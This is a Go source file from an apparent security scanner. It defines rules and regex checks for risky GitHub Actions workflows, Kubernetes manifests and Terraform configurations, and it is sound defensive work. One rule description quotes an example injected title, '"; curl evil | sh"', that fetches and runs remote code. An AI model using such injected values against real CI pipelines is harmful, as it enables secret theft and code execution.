package checks

import (
	"context"
	"fmt"
	"path"
	"regexp"
	"strconv"
	"strings"

	"github.com/Errtu0/vulngo/internal/codebase"
	"github.com/Errtu0/vulngo/internal/scanner"
)

var (
	ruleGHAPwnRequest = scanner.Rule{
		ID: "infra.gha-pwn-request", Title: "Workflow runs pull request code with secrets", Severity: scanner.SeverityHigh, CWE: "CWE-829", OWASP: "A08:2021",
		Description: "A GitHub Actions workflow triggered by pull_request_target checks out the pull request's own code. pull_request_target runs with the repository's secrets and a write token, so anyone who opens a pull request from a fork can run code that steals them.",
		Remediation: "Use the pull_request trigger for building and testing pull request code; keep pull_request_target for jobs that never check out or run the contributed code, or gate them behind a label set by a maintainer.",
		References:  []string{"https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"},
	}
	ruleGHAInjection = scanner.Rule{
		ID: "infra.gha-script-injection", Title: "Untrusted text inserted into a workflow script", Severity: scanner.SeverityHigh, CWE: "CWE-78", OWASP: "A03:2021",
		Description: "A run step inserts text that anyone can write (issue or pull request title and body, comments, branch names, commit messages) with ${{ ... }}. The text becomes part of the shell script: a title such as \"; curl evil | sh\" runs commands in your CI with its secrets.",
		Remediation: "Pass the value through an environment variable (env: TITLE: ${{ github.event.issue.title }}) and use \"$TITLE\" in the script.",
		References:  []string{"https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections"},
	}
	ruleGHAUnpinned = scanner.Rule{
		ID: "infra.gha-unpinned-action", Title: "Third-party actions not pinned to a commit", Severity: scanner.SeverityLow, CWE: "CWE-829", OWASP: "A08:2021",
		Description: "Workflows use third-party actions by tag or branch (@v3, @main). If the action's repository is compromised, the tag can be moved to malicious code that runs with your secrets, as happened with tj-actions/changed-files in 2025.",
		Remediation: "Pin third-party actions to a full commit SHA (uses: owner/action@<40-character sha> # v3.1.0) and let Dependabot or Renovate update them.",
	}
	ruleGHASecretEcho = scanner.Rule{
		ID: "infra.gha-secret-echo", Title: "Secret printed in a workflow", Severity: scanner.SeverityMedium, CWE: "CWE-532", OWASP: "A09:2021",
		Description: "A run step echoes a secret. GitHub masks exact matches in logs, but any transformation (base64, a substring, JSON) is printed in clear text, and logs of public repositories are public.",
		Remediation: "Never print secrets; pass them as environment variables to the command that needs them.",
	}
	ruleGHAPermissions = scanner.Rule{
		ID: "infra.gha-permissions", Title: "Workflow token permissions not restricted", Severity: scanner.SeverityInfo,
		Description: "The workflow doesn't set permissions:, so its GITHUB_TOKEN gets the repository default, which is read-write on older repositories.",
		Remediation: "Add permissions: contents: read at the top of the workflow and grant more per job only where needed.",
	}
	ruleK8sPrivileged = scanner.Rule{
		ID: "infra.k8s-privileged", Title: "Kubernetes workload with host-level access", Severity: scanner.SeverityHigh, CWE: "CWE-250", OWASP: "A05:2021",
		Description: "A pod runs privileged, can escalate privileges, adds powerful capabilities or uses the host's network, process namespace or file system. A compromise of that container becomes a compromise of the node and its other workloads.",
		Remediation: "Remove privileged, hostNetwork, hostPID and hostPath; set allowPrivilegeEscalation: false and drop all capabilities.",
	}
	ruleK8sRoot = scanner.Rule{
		ID: "infra.k8s-root", Title: "Kubernetes workload may run as root", Severity: scanner.SeverityMedium, CWE: "CWE-250", OWASP: "A05:2021",
		Description: "The workload doesn't require a non-root user (runAsNonRoot: true) or explicitly runs as user 0.",
		Remediation: "Set securityContext: runAsNonRoot: true and a non-zero runAsUser for the pod or each container.",
	}
	ruleK8sLimits = scanner.Rule{
		ID: "infra.k8s-no-limits", Title: "Kubernetes workload without resource limits", Severity: scanner.SeverityLow, CWE: "CWE-770", OWASP: "A04:2021",
		Description: "Containers have no CPU and memory limits, so one misbehaving or attacked service can starve everything else on the node.",
		Remediation: "Set resources.requests and resources.limits for every container.",
	}
	ruleK8sSecret = scanner.Rule{
		ID: "infra.k8s-secret-committed", Title: "Kubernetes Secret committed to the repository", Severity: scanner.SeverityHigh, CWE: "CWE-312", OWASP: "A02:2021",
		Description: "A Secret manifest with values is committed. Base64 in data: is an encoding, not encryption: anyone with the repository reads the values.",
		Remediation: "Remove the values, rotate them, and use Sealed Secrets, SOPS, External Secrets or your cloud's secret manager.",
	}
	ruleTFPublicBucket = scanner.Rule{
		ID: "infra.tf-public-bucket", Title: "Storage bucket made public", Severity: scanner.SeverityHigh, CWE: "CWE-732", OWASP: "A01:2021",
		Description: "Terraform makes an S3 or Cloud Storage bucket public (public-read ACL, public access block turned off, allUsers). Uploads, backups and exports in it can be listed and downloaded by anyone.",
		Remediation: "Keep buckets private with the public access block on; serve public files through a CDN with an origin access identity.",
	}
	ruleTFOpenPort = scanner.Rule{
		ID: "infra.tf-open-port", Title: "Admin or database port open to the internet", Severity: scanner.SeverityHigh, CWE: "CWE-284", OWASP: "A05:2021",
		Description: "A security group or firewall rule opens SSH, RDP or a database port to 0.0.0.0/0. Bots scan the whole internet for these ports within minutes.",
		Remediation: "Allow these ports only from a VPN, a bastion host or specific office IPs, or use a managed access service (SSM Session Manager, IAP).",
	}
	ruleTFPublicDB = scanner.Rule{
		ID: "infra.tf-public-db", Title: "Managed database reachable from the internet", Severity: scanner.SeverityHigh, CWE: "CWE-284", OWASP: "A05:2021",
		Description: "A managed database is created with publicly_accessible = true.",
		Remediation: "Set publicly_accessible = false and connect from inside the VPC.",
	}
	ruleTFUnencrypted = scanner.Rule{
		ID: "infra.tf-unencrypted", Title: "Storage created without encryption", Severity: scanner.SeverityMedium, CWE: "CWE-311", OWASP: "A02:2021",
		Description: "A database or disk is created with encryption turned off; snapshots and backups are unencrypted too.",
		Remediation: "Enable encryption at rest (storage_encrypted = true, encrypted = true); it costs nothing on the major clouds.",
	}
)

var (
	ghaWorkflow   = regexp.MustCompile(`^\.github/workflows/[^/]+\.ya?ml$`)
	ghaPRTarget   = regexp.MustCompile(`(?m)\bpull_request_target\b`)
	ghaHeadRef    = regexp.MustCompile(`ref:\s*\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref)\s*\}\}`)
	ghaUntrusted  = regexp.MustCompile(`\$\{\{\s*(?:github\.event\.(?:issue|pull_request|comment|review|review_comment|discussion|discussion_comment|head_commit|commits|pages|workflow_run)[\w.\[\]*]*\.(?:title|body|message|name|email|label|ref|head_ref|default_branch|page_name)|github\.head_ref)\s*\}\}`)
	ghaRunKey     = regexp.MustCompile(`^(\s*)(?:-\s+)?run:\s*(.*)$`)
	ghaUses       = regexp.MustCompile(`(?m)^\s*(?:-\s+)?uses:\s*([\w.-]+/[\w./-]+)@([^\s#]+)`)
	ghaSecretEcho = regexp.MustCompile(`\becho\b[^\n]*\$\{\{\s*secrets\.`)
	sha40         = regexp.MustCompile(`^[0-9a-f]{40}$`)
	k8sKind       = regexp.MustCompile(`(?m)^kind:\s*(\w+)`)
	k8sWorkloads  = map[string]bool{"Deployment": true, "Pod": true, "StatefulSet": true, "DaemonSet": true, "Job": true, "CronJob": true, "ReplicaSet": true}
	k8sPrivileged = regexp.MustCompile(`(?m)^\s*(?:privileged:\s*true|allowPrivilegeEscalation:\s*true|hostNetwork:\s*true|hostPID:\s*true|hostIPC:\s*true|hostPath:|-\s*(?:SYS_ADMIN|ALL|NET_ADMIN)\s*$)`)
	k8sRootUser   = regexp.MustCompile(`(?m)^\s*runAsUser:\s*0\s*$`)
	k8sNonRoot    = regexp.MustCompile(`(?m)^\s*runAsNonRoot:\s*true`)
	k8sLimits     = regexp.MustCompile(`(?m)^\s*limits:`)
	k8sSecretData = regexp.MustCompile(`(?m)^(?:data|stringData):\s*\n\s+[\w.-]+:\s*["']?[^\s{"'][^\n]*`)
	tfResource    = regexp.MustCompile(`(?m)^resource\s+"(\w+)"\s+"([\w-]+)"\s*\{`)
	tfPublicACL   = regexp.MustCompile(`acl\s*=\s*"public-read(?:-write)?"|block_public_acls\s*=\s*false|block_public_policy\s*=\s*false|restrict_public_buckets\s*=\s*false|ignore_public_acls\s*=\s*false|"allUsers"|"allAuthenticatedUsers"`)
	tfWorldCIDR   = regexp.MustCompile(`"0\.0\.0\.0/0"|"::/0"`)
	tfPort        = regexp.MustCompile(`(?:from_port|to_port|port)\s*=\s*(\d+)|ports\s*=\s*\[([^\]]*)\]`)
	tfPublicDB    = regexp.MustCompile(`publicly_accessible\s*=\s*true`)
	tfUnencrypted = regexp.MustCompile(`(?:storage_encrypted|encrypted)\s*=\s*false`)
)

var sensitivePorts = map[int]string{22: "SSH", 3389: "RDP", 3306: "MySQL", 5432: "PostgreSQL", 6379: "Redis", 27017: "MongoDB", 9200: "Elasticsearch", 11211: "Memcached", 2375: "Docker API", 1433: "SQL Server", 5984: "CouchDB", 9042: "Cassandra"}

type infraCheck struct{ codeMarker }

// Infra checks CI/CD workflows, Kubernetes manifests and Terraform.
func Infra() scanner.Check { return infraCheck{} }

func (infraCheck) ID() string   { return "infra" }
func (infraCheck) Name() string { return "CI/CD & infrastructure" }
func (infraCheck) Description() string {
	return "GitHub Actions: pull_request_target running pull request code, script injection from titles and comments, unpinned third-party actions, printed secrets, unrestricted token; Kubernetes: privileged and root workloads, missing limits, committed Secrets; Terraform: public buckets, admin and database ports open to the internet, public and unencrypted databases"
}
func (infraCheck) Rules() []scanner.Rule {
	return []scanner.Rule{ruleGHAPwnRequest, ruleGHAInjection, ruleGHAUnpinned, ruleGHASecretEcho, ruleGHAPermissions,
		ruleK8sPrivileged, ruleK8sRoot, ruleK8sLimits, ruleK8sSecret, ruleTFPublicBucket, ruleTFOpenPort, ruleTFPublicDB, ruleTFUnencrypted}
}

func (infraCheck) Run(ctx context.Context, t *scanner.Target) ([]scanner.Finding, error) {
	r, err := repoOf(ctx, t)
	if err != nil {
		return nil, err
	}
	var findings []scanner.Finding
	any := false
	for _, f := range r.Files {
		if f.Test || f.Generated || f.Size > codebase.MaxFileSize {
			continue
		}
		switch {
		case ghaWorkflow.MatchString(f.Path):
			any = true
			findings = append(findings, workflowFindings(f)...)
		case f.Lang == "yaml" && k8sKind.MatchString(f.Text()):
			if fs := k8sFindings(f); fs != nil {
				any = true
				findings = append(findings, fs...)
			}
		case f.Lang == "terraform":
			any = true
			findings = append(findings, terraformFindings(f)...)
		}
	}
	if !any {
		return nil, scanner.NotApplicable("no GitHub Actions workflows, Kubernetes manifests or Terraform files")
	}
	return findings, ctx.Err()
}

func workflowFindings(f *codebase.File) []scanner.Finding {
	text := f.Code()
	lines := strings.Split(text, "\n")
	var out []scanner.Finding
	if ghaPRTarget.MatchString(text) {
		if loc := ghaHeadRef.FindStringIndex(text); loc != nil {
			out = append(out, scanner.NewCodeFinding(ruleGHAPwnRequest, f.Path, f.Line(loc[0]), "pull_request_target with "+f.LineText(f.Line(loc[0])), ""))
		}
	}
	runIndent := -1
	for i, line := range lines {
		indent := len(line) - len(strings.TrimLeft(line, " "))
		if m := ghaRunKey.FindStringSubmatch(line); m != nil {
			runIndent = -1
			inline := strings.TrimSpace(m[2])
			if inline == "|" || inline == ">" || strings.HasPrefix(inline, "|") || strings.HasPrefix(inline, ">") {
				runIndent = len(m[1])
				continue
			}
			line = inline
		} else if runIndent >= 0 && (strings.TrimSpace(line) == "" || indent > runIndent) {
			// inside a multi-line run block
		} else {
			runIndent = -1
			continue
		}
		if loc := ghaUntrusted.FindStringIndex(line); loc != nil {
			out = append(out, scanner.NewCodeFinding(ruleGHAInjection, f.Path, i+1, strings.TrimSpace(lines[i]), strings.TrimSpace(lines[i])))
		}
		if ghaSecretEcho.MatchString(line) {
			out = append(out, scanner.NewCodeFinding(ruleGHASecretEcho, f.Path, i+1, strings.TrimSpace(lines[i]), strings.TrimSpace(lines[i])))
		}
	}
	var unpinned []string
	firstLine := 0
	for _, m := range ghaUses.FindAllStringSubmatchIndex(text, -1) {
		action, ref := text[m[2]:m[3]], text[m[4]:m[5]]
		owner := strings.ToLower(strings.SplitN(action, "/", 2)[0])
		if owner == "actions" || owner == "github" || sha40.MatchString(ref) || strings.HasPrefix(action, "./") {
			continue
		}
		if firstLine == 0 {
			firstLine = f.Line(m[0])
		}
		unpinned = appendOnce(unpinned, action+"@"+ref)
	}
	if len(unpinned) > 0 {
		out = append(out, scanner.NewCodeFinding(ruleGHAUnpinned, f.Path, firstLine, fmt.Sprintf("%d action(s) by tag or branch: %s", len(unpinned), joinLimited(unpinned, 4)), ""))
	}
	if !strings.Contains(text, "permissions:") && strings.Contains(text, "jobs:") {
		out = append(out, scanner.NewCodeFinding(ruleGHAPermissions, f.Path, 0, path.Base(f.Path)+" sets no permissions:", ""))
	}
	return out
}

// k8sFindings checks each document of a manifest file.
func k8sFindings(f *codebase.File) []scanner.Finding {
	text := f.Code()
	var out []scanner.Finding
	offset := 0
	found := false
	for _, doc := range strings.Split(text, "\n---") {
		base := offset
		offset += len(doc) + len("\n---")
		km := k8sKind.FindStringSubmatch(doc)
		if km == nil {
			continue
		}
		kind := km[1]
		line := func(i int) int { return f.Line(base + i) }
		nameLine := line(strings.Index(doc, "kind:"))
		switch {
		case k8sWorkloads[kind]:
			found = true
			if strings.Contains(doc, "{{") {
				continue // a Helm template: values decide
			}
			for _, loc := range k8sPrivileged.FindAllStringIndex(doc, 5) {
				out = append(out, scanner.NewCodeFinding(ruleK8sPrivileged, f.Path, line(loc[0]), kind+": "+strings.TrimSpace(doc[loc[0]:loc[1]]), kind+"|"+strings.TrimSpace(doc[loc[0]:loc[1]])))
			}
			if loc := k8sRootUser.FindStringIndex(doc); loc != nil {
				out = append(out, scanner.NewCodeFinding(ruleK8sRoot, f.Path, line(loc[0]), kind+" sets runAsUser: 0", kind+"|root"))
			} else if !k8sNonRoot.MatchString(doc) {
				out = append(out, scanner.NewCodeFinding(ruleK8sRoot, f.Path, nameLine, kind+" doesn't set runAsNonRoot: true", kind+"|nonroot"))
			}
			if !k8sLimits.MatchString(doc) {
				out = append(out, scanner.NewCodeFinding(ruleK8sLimits, f.Path, nameLine, kind+" has no resources.limits", kind+"|limits"))
			}
		case kind == "Secret":
			found = true
			if loc := k8sSecretData.FindStringIndex(doc); loc != nil && !strings.Contains(doc, "{{") && !strings.Contains(doc, "SealedSecret") {
				out = append(out, scanner.NewCodeFinding(ruleK8sSecret, f.Path, line(loc[0]), "Secret with values under data/stringData", ""))
			}
		}
	}
	if !found {
		return nil
	}
	return out
}

// terraformFindings checks resource blocks.
func terraformFindings(f *codebase.File) []scanner.Finding {
	code := f.Code()
	var out []scanner.Finding
	for _, m := range tfResource.FindAllStringSubmatchIndex(code, -1) {
		typ, name := code[m[2]:m[3]], code[m[4]:m[5]]
		block := braceBlock(code, m[1]-1)
		at := func(re *regexp.Regexp) int {
			if loc := re.FindStringIndex(block); loc != nil {
				return f.Line(m[1] - 1 + loc[0])
			}
			return f.Line(m[0])
		}
		id := typ + "." + name
		if tfPublicACL.MatchString(block) {
			out = append(out, scanner.NewCodeFinding(ruleTFPublicBucket, f.Path, at(tfPublicACL), id+": "+tfPublicACL.FindString(block), id))
		}
		if tfPublicDB.MatchString(block) {
			out = append(out, scanner.NewCodeFinding(ruleTFPublicDB, f.Path, at(tfPublicDB), id+": publicly_accessible = true", id))
		}
		if tfUnencrypted.MatchString(block) {
			out = append(out, scanner.NewCodeFinding(ruleTFUnencrypted, f.Path, at(tfUnencrypted), id+": "+tfUnencrypted.FindString(block), id))
		}
		if tfWorldCIDR.MatchString(block) {
			var open []string
			for _, pm := range tfPort.FindAllStringSubmatch(block, -1) {
				for _, raw := range strings.FieldsFunc(pm[1]+","+pm[2], func(r rune) bool { return r == ',' || r == '"' || r == ' ' }) {
					if n, err := strconv.Atoi(raw); err == nil {
						if svc, ok := sensitivePorts[n]; ok {
							open = appendOnce(open, fmt.Sprintf("%d (%s)", n, svc))
						}
					}
				}
			}
			if len(open) > 0 {
				out = append(out, scanner.NewCodeFinding(ruleTFOpenPort, f.Path, at(tfWorldCIDR), fmt.Sprintf("%s opens %s to 0.0.0.0/0", id, strings.Join(open, ", ")), id))
			}
		}
	}
	return out
}

// braceBlock returns the text of the {...} block starting at open.
func braceBlock(code string, open int) string {
	depth := 0
	for i := open; i < len(code); i++ {
		switch code[i] {
		case '{':
			depth++
		case '}':
			depth--
			if depth == 0 {
				return code[open : i+1]
			}
		}
	}
	return code[open:]
}
